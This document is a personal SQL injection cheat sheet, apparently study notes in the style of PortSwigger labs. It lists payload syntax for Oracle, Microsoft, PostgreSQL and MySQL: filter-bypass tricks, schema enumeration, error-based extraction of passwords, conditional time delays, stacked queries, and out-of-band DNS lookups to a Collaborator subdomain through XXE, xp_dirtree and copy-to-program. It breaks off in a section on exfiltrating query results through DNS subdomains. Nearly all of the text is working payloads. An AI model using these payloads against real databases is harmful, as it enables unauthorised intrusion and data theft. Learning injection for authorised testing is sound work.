- Quick syntax lookup across databases — once you know WHICH database, come here for the exact syntax

---
## String Concatenation
| DB | Syntax |
|---|---|
| Oracle | `'foo'\|\|'bar'` |
| Microsoft | `'foo'+'bar'` |
| PostgreSQL | `'foo'\|\|'bar'` |
| MySQL | `'foo' 'bar'` (space between) or `CONCAT('foo','bar')` |

---
## Substring (1-based offset)
```sql
SUBSTR('foobar', 4, 2)       -- Oracle
SUBSTRING('foobar', 4, 2)    -- Microsoft, PostgreSQL, MySQL
```
→ all return `ba`

---
## Comments
| DB | Syntax |
|---|---|
| Oracle | `--comment` |
| Microsoft | `--comment` or `/*comment*/` |
| PostgreSQL | `--comment` or `/*comment*/` |
| MySQL | `#comment` or `-- comment` (space after `--`) or `/*comment*/` |

---
## Bypassing Filters (no encoding needed)
- SQL keywords aren't case-sensitive — `SeLeCT` instead of `SELECT`
- Inline comments instead of spaces, if a filter expects `SELECT username FROM` with literal spaces:
```sql
SELECT/**/username/**/FROM/**/users
```
- MySQL-only: versioned comments execute but hide the keyword from naive filters — `/*!SELECT*/` still runs as `SELECT`
- For encoding-based bypasses (URL-encoding, `CHAR()`, XML entities) see [[SQL Injection — Filter Bypass via Encoding]]

---
## Database Version
```sql
SELECT banner FROM v$version          -- Oracle
SELECT @@version                      -- Microsoft, MySQL
SELECT version()                      -- PostgreSQL
```

---
## List Tables / Columns
```sql
SELECT * FROM all_tables                                              -- Oracle
SELECT * FROM all_tab_columns WHERE table_name = 'USERS'              -- Oracle

SELECT * FROM information_schema.tables                               -- MS/PG/MySQL
SELECT * FROM information_schema.columns WHERE table_name = 'USERS'   -- MS/PG/MySQL
```

---
## Conditional Errors
```sql
SELECT CASE WHEN (cond) THEN TO_CHAR(1/0) ELSE NULL END FROM dual        -- Oracle
SELECT CASE WHEN (cond) THEN 1/0 ELSE NULL END                          -- Microsoft
1 = (SELECT CASE WHEN (cond) THEN 1/(SELECT 0) ELSE NULL END)           -- PostgreSQL
SELECT IF(cond,(SELECT table_name FROM information_schema.tables),'a') -- MySQL
```

---
## Extracting Data via Visible Errors
```sql
SELECT 'foo' WHERE 1 = (SELECT 'secret')
-- Microsoft: Conversion failed when converting the varchar value 'secret' to data type int.

SELECT CAST((SELECT password FROM users LIMIT 1) AS int)
-- PostgreSQL: invalid input syntax for integer: "secret"

SELECT 'foo' WHERE 1=1 AND EXTRACTVALUE(1, CONCAT(0x5c, (SELECT 'secret')))
-- MySQL: XPATH syntax error: '\secret'
```

---
## Batched / Stacked Queries (run a 2nd query, no results returned — blind use only)
```sql
QUERY-1; QUERY-2     -- Microsoft, PostgreSQL, MySQL
```
- Oracle doesn't support this at all
- MySQL: usually can't be used for injection UNLESS the app's PHP/Python DB driver happens to allow it

---
## Unconditional Time Delay (10 sec)
```sql
dbms_pipe.receive_message(('a'),10)   -- Oracle
WAITFOR DELAY '0:0:10'                -- Microsoft
SELECT pg_sleep(10)                   -- PostgreSQL
SELECT SLEEP(10)                      -- MySQL
```

---
## Conditional Time Delay
```sql
SELECT CASE WHEN (cond) THEN 'a'||dbms_pipe.receive_message(('a'),10) ELSE NULL END FROM dual  -- Oracle
IF (cond) WAITFOR DELAY '0:0:10'                                                               -- Microsoft
SELECT CASE WHEN (cond) THEN pg_sleep(10) ELSE pg_sleep(0) END                                 -- PostgreSQL
SELECT IF(cond,SLEEP(10),'a')                                                                  -- MySQL
```

---
## DNS Lookup (needs Burp Collaborator subdomain)
```sql
-- Oracle (unpatched, via XXE)
SELECT EXTRACTVALUE(xmltype('<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE root [ <!ENTITY % remote SYSTEM "http://SUBDOMAIN/"> %remote;]>'),'/l') FROM dual
-- Oracle (patched, needs elevated privs)
SELECT UTL_INADDR.get_host_address('SUBDOMAIN')

-- Microsoft
exec master..xp_dirtree '//SUBDOMAIN/a'

-- PostgreSQL
copy (SELECT '') to program 'nslookup SUBDOMAIN'

-- MySQL (Windows targets only)
LOAD_FILE('\\\\SUBDOMAIN\\a')
SELECT ... INTO OUTFILE '\\\\SUBDOMAIN\a'
```

---
## DNS Lookup + Data Exfiltration (same idea, data goes IN the subdomain)
```sql
-- Microsoft (easiest to read, use this as the mental template)
declare @p varchar(1024); set @p=(SELECT YOUR-QUERY); exec('master..xp_dirtree